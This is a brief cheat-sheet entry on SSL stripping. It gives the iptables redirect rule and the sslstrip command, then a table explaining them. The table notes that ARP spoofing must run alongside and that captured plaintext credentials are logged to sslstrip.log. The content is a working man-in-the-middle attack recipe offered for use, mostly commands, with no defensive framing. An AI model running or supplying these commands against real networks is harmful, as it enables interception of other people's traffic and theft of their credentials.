# SSL Stripping — Classic sslstrip (Moxie Marlinspike's original)

```bash
sudo iptables -t nat -A PREROUTING -p tcp --destination-port 80 -j REDIRECT --to-port 10000
sudo sslstrip -l 10000
```

## Breakdown

| Command / flag | Meaning |
|---|---|
| `iptables -t nat -A PREROUTING ... -j REDIRECT --to-port 10000` | Required setup step: transparently redirects all intercepted port-80 traffic to the local port sslstrip listens on, since sslstrip itself does not do ARP poisoning or packet interception — it only works on traffic already routed to it (you still need Ettercap/Bettercap's `arp.spoof` running in parallel to actually get the victim's traffic to your machine). |
| `-l 10000` | Listen port, must match the iptables redirect target. |

Logs of captured plaintext credentials/data are written to `sslstrip.log` in the working directory by default.
